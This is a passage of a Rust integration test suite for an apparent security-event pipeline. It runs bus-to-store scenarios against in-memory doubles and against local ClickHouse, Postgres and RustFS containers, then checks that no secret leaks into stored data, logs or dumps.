        .unwrap_or_default()
        .to_owned();
    assert!(detail.contains("reason=malformed_json"), "{detail}");
    for d in got {
        d.ack().await.unwrap();
    }

    // ---- No clear secret anywhere: events, documents, rows, checkpoints, logs, metrics,
    // dead-letter details, and (real run) the backends' own dumps.
    let mut parts: Vec<(&str, String)> = vec![
        ("events", serde_json::to_string(&events).unwrap()),
        (
            "documents and rows",
            everything(&target.read, &s2.sinks).await,
        ),
        ("metrics", metrics),
        ("dead-letter detail", detail),
        ("logs", String::from_utf8_lossy(&logs.bytes()).into_owned()),
    ];
    if let Some(d) = dump {
        parts.push(("backend dumps", d()));
    }
    for (what, text) in &parts {
        for (i, s) in sc.secrets.iter().enumerate() {
            if let Some(at) = text.find(s.as_str()) {
                let from = text[..at]
                    .char_indices()
                    .rev()
                    .nth(300)
                    .map_or(0, |(i, _)| i);
                panic!(
                    "{}: secret #{i} found in {what}: …{}",
                    target.label,
                    &text[from..at]
                );
            }
        }
    }
    eprintln!(
        "{}: {} events stored ({} inputs), {} sessions, {} alerts, {} indicators in {:.1} s",
        target.label,
        events.len(),
        sc.ids.len(),
        latest.len(),
        alerts.len(),
        indicators.len(),
        elapsed.as_secs_f64()
    );
    drop(nats);
}

/// The doubles as a test target.
fn doubles(label: &'static str) -> Target {
    let store_env: Arc<dyn Env> =
        Arc::new(ScenarioClock::new(TEST_START_UNIX_SECS + BUS_DELAY_SECS));
    let backends = StoreBackends::memory(store_env.clone());
    Target {
        label,
        cfg: workers_config(StoreKind::Memory),
        shared: Some(backends.clone()),
        read: backends,
        store_env,
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn bus_to_store_on_the_doubles() {
    let _one = docker::stack_lock().lock().await;
    run(doubles("doubles"), Carrier::Any, 71, None).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn bus_to_store_with_a_bus_clock_a_year_ahead() {
    let _one = docker::stack_lock().lock().await;
    let a_year = Carrier::InProcessLater(365 * 86_400);
    run(doubles("doubles, bus a year ahead"), a_year, 73, None).await;
}

const STORE_PASSWORD: &str = "rsh-workers-e2e";
const S3_ACCESS: &str = "rsh-workers-e2e-access";

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn bus_to_store_on_real_backends() {
    let _one = docker::stack_lock().lock().await;
    if ![
        docker::CLICKHOUSE_IMAGE,
        docker::POSTGRES_IMAGE,
        docker::RUSTFS_IMAGE,
    ]
    .iter()
    .all(|i| docker::image_present(i))
    {
        eprintln!("rsh-workers: the store images are not all present locally; skipping");
        return;
    }
    let manifest = env!("CARGO_MANIFEST_DIR");
    let dev_xml = format!(
        "{manifest}/../../deploy/dev/clickhouse/config.d/rsh-dev.xml:/etc/clickhouse-server/config.d/rsh-dev.xml:ro"
    );
    let test_xml = format!(
        "{manifest}/tests/fixtures/e2e/clickhouse-test-memory.xml:/etc/clickhouse-server/config.d/zz-rsh-workers-test.xml:ro"
    );
    let Some(ch) = docker::Container::start(
        "ch",
        docker::CLICKHOUSE_IMAGE,
        &[
            ("CLICKHOUSE_DB", "rsh"),
            ("CLICKHOUSE_USER", "rsh"),
            ("CLICKHOUSE_PASSWORD", STORE_PASSWORD),
            ("CLICKHOUSE_DEFAULT_ACCESS_MANAGEMENT", "1"),
        ],
        &[
            "--memory",
            "768m",
            "--ulimit",
            "nofile=262144:262144",
            "-v",
            &dev_xml,
            "-v",
            &test_xml,
        ],
        8123,
    ) else {
        return;
    };
    let Some(pg) = docker::Container::start(
        "pg",
        docker::POSTGRES_IMAGE,
        &[
            ("POSTGRES_USER", "rsh"),
            ("POSTGRES_PASSWORD", STORE_PASSWORD),
            ("POSTGRES_DB", "rsh"),
        ],
        &["--memory", "256m"],
        5432,
    ) else {
        return;
    };
    let Some(s3) = docker::Container::start(
        "s3",
        docker::RUSTFS_IMAGE,
        &[
            ("RUSTFS_ACCESS_KEY", S3_ACCESS),
            ("RUSTFS_SECRET_KEY", STORE_PASSWORD),
            ("RUSTFS_REGION", "us-east-1"),
            ("RUSTFS_VOLUMES", "/data"),
            ("RUSTFS_ADDRESS", "0.0.0.0:9000"),
            ("RUSTFS_CONSOLE_ENABLE", "false"),
            ("RUSTFS_OBS_LOGGER_LEVEL", "warn"),
        ],
        &["--memory", "384m", "-v", "/data"],
        9000,
    ) else {
        return;
    };

    let mut cfg = workers_config(StoreKind::Remote);
    // ClickHouse expires rows by event date (credential events after 90 days by default), and
    // the scenario's dates are fixed.
    let keep = &mut cfg.store.connection.retention;
    keep.events_total_days = 20_000;
    keep.events_hot_days = 20_000;
    keep.credentials_days = 20_000;
    keep.source_rollup_days = 20_000;
    keep.aggregates_days = None;
    let c = &mut cfg.store.connection;
    c.clickhouse.url = format!("http://127.0.0.1:{}", ch.port);
    c.clickhouse.database = "rsh".into();
    c.clickhouse.user = "rsh".into();
    c.clickhouse.password = rsh_store::Secret::new(STORE_PASSWORD);
    c.postgres.url = rsh_store::Secret::new(format!(
        "postgres://rsh:{STORE_PASSWORD}@127.0.0.1:{}/rsh?sslmode=disable",
        pg.port
    ));
    c.postgres.max_connections = 8;
    c.s3.endpoint = format!("http://127.0.0.1:{}", s3.port);
    c.s3.region = "us-east-1".into();
    c.s3.access_key_id = S3_ACCESS.into();
    c.s3.secret_access_key = rsh_store::Secret::new(STORE_PASSWORD);
    cfg.validate().unwrap();
    cfg.production_guard()
        .expect_err("the in-process bus is still configured");

    // Schema, migrations and bucket: what `just dev-migrate` does before the workers start.
    let store_env: Arc<dyn Env> = Arc::new(SystemEnv::default());
    let conn = cfg.store.connection.clone();
    let deadline = Instant::now() + Duration::from_secs(120);
    let ch_store = rsh_store::events::ClickHouseEventStore::new(
        conn.clickhouse.clone(),
        conn.retention.clone(),
        store_env.clone(),
    )
    .unwrap();
    while ch_store.ensure_schema().await.is_err() {
        assert!(Instant::now() < deadline, "clickhouse:\n{}", ch.logs());
        tokio::time::sleep(Duration::from_millis(500)).await;
    }
    while rsh_store::state::migrate(&conn.postgres).await.is_err() {
        assert!(Instant::now() < deadline, "postgres:\n{}", pg.logs());
        tokio::time::sleep(Duration::from_millis(500)).await;
    }
    let bucket = rsh_store::objects::S3ObjectStore::new(
        &conn.s3,
        rsh_store::objects::ObjectKind::Artifact,
        store_env.clone(),
    )
    .unwrap();
    while bucket.ensure_bucket().await.is_err() {
        assert!(Instant::now() < deadline, "rustfs:\n{}", s3.logs());
        tokio::time::sleep(Duration::from_millis(500)).await;
    }
    // `--check`'s reachability against the real store (the bus part is the memory bus here).
    for r in app::check_reachability(&cfg, store_env.clone()).await {
        assert!(r.ok, "{} {}", r.what, r.detail);
    }

    let read = StoreBackends::connect(&conn, store_env.clone()).unwrap();
    let target = Target {
        label: "real",
        cfg,
        shared: None,
        read,
        store_env,
    };
    let dump = || {
        let mut out = pg
            .exec(&["pg_dump", "-U", "rsh", "-d", "rsh", "--data-only"])
            .unwrap_or_default();
        let auth = ["--user", "rsh", "--password", STORE_PASSWORD];
        let tables = ch
            .exec(
                &[
                    &["clickhouse-client"][..],
                    &auth[..],
                    &[
                        "--query",
                        "SELECT name FROM system.tables WHERE database = 'rsh'",
                    ][..],
                ]
                .concat(),
            )
            .unwrap_or_default();
        for t in tables.lines() {
            let q = format!("SELECT * FROM rsh.`{t}` FORMAT JSONEachRow");
            out.push_str(
                &ch.exec(&[&["clickhouse-client"][..], &auth[..], &["--query", &q][..]].concat())
                    .unwrap_or_default(),
            );
        }
        assert!(out.len() > 1000, "the dumps are empty");
        out
    };
    run(target, Carrier::Any, 72, Some(&dump)).await;
    drop((ch, pg, s3));
}
